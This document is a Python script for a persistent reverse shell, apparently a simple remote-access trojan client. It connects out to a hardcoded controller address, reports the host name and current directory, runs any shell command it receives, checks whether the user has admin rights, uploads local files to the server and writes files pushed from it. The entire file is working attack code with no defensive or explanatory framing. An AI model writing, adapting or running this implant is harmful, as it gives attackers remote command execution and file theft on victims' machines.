#!/usr/bin/env python3
import socket
import subprocess
import os
import ctypes
import platform
import time


def send_file_to_server(client_socket, filepath):
    try:
        if os.path.exists(filepath):
            filename = os.path.basename(filepath)
            client_socket.send(f"READY_TO_SEND".encode())

            with open(filepath, 'rb') as f:
                while True:
                    chunk = f.read(4096)
                    if not chunk:
                        break
                    client_socket.send(chunk)
            client_socket.send(b"FILE_TRANSFER_COMPLETE")
            print(f"[+] Sent {filename}")
            return "[+] File sent"
        else:
            return "[-] File not found"
    except Exception as e:
        return f"[-] Error: {e}"


def receive_file(client_socket, filename):
    try:
        print(f"[*] Receiving file: {filename}")
        client_socket.send("READY".encode())

        with open(filename, 'wb') as f:
            while True:
                data = client_socket.recv(4096)
                if data.endswith(b"FILE_TRANSFER_COMPLETE"):
                    f.write(data[:-22])
                    break
                f.write(data)
        print(f"[+] Got {filename}")
        return "[+] File received"
    except Exception as e:
        return f"[-] Error: {e}"


def connect():
    server_ip = '192.168.195.132'
    server_port = 8080

    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((server_ip, server_port))
            print("[+] Connected")

            info = f"{platform.node()} - {os.getcwd()}"
            s.send(info.encode())

            while True:
                cmd = s.recv(4096).decode()
                if not cmd:
                    break

                if cmd == "exit":
                    break
                elif cmd.startswith("cd "):
                    try:
                        os.chdir(cmd[3:])
                        result = f"Changed to {os.getcwd()}"
                    except:
                        result = "Path not found"
                elif cmd == "pwd":
                    result = os.getcwd()
                elif cmd == "dir" or cmd == "ls":
                    files = os.listdir()
                    result = "\n".join(files) if files else "Empty directory"
                elif cmd == "priv":
                    try:
                        if ctypes.windll.shell32.IsUserAnAdmin():
                            result = "Admin user"
                        else:
                            result = "Standard user"
                    except:
                        result = "Unknown"
                elif cmd.startswith("RECEIVE_FILE<"):
                    filename = cmd[13:-1]
                    result = receive_file(s, filename)
                elif cmd.startswith("SEND_FILE<"):
                    filepath = cmd[10:-1]
                    result = send_file_to_server(s, filepath)
                else:
                    try:
                        proc = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=10)
                        result = proc.stdout + proc.stderr
                        if not result:
                            result = "Done"
                    except:
                        result = "Command failed"

                s.send(result.encode())

            s.close()
        except:
            time.sleep(5)


if __name__ == "__main__":
    connect()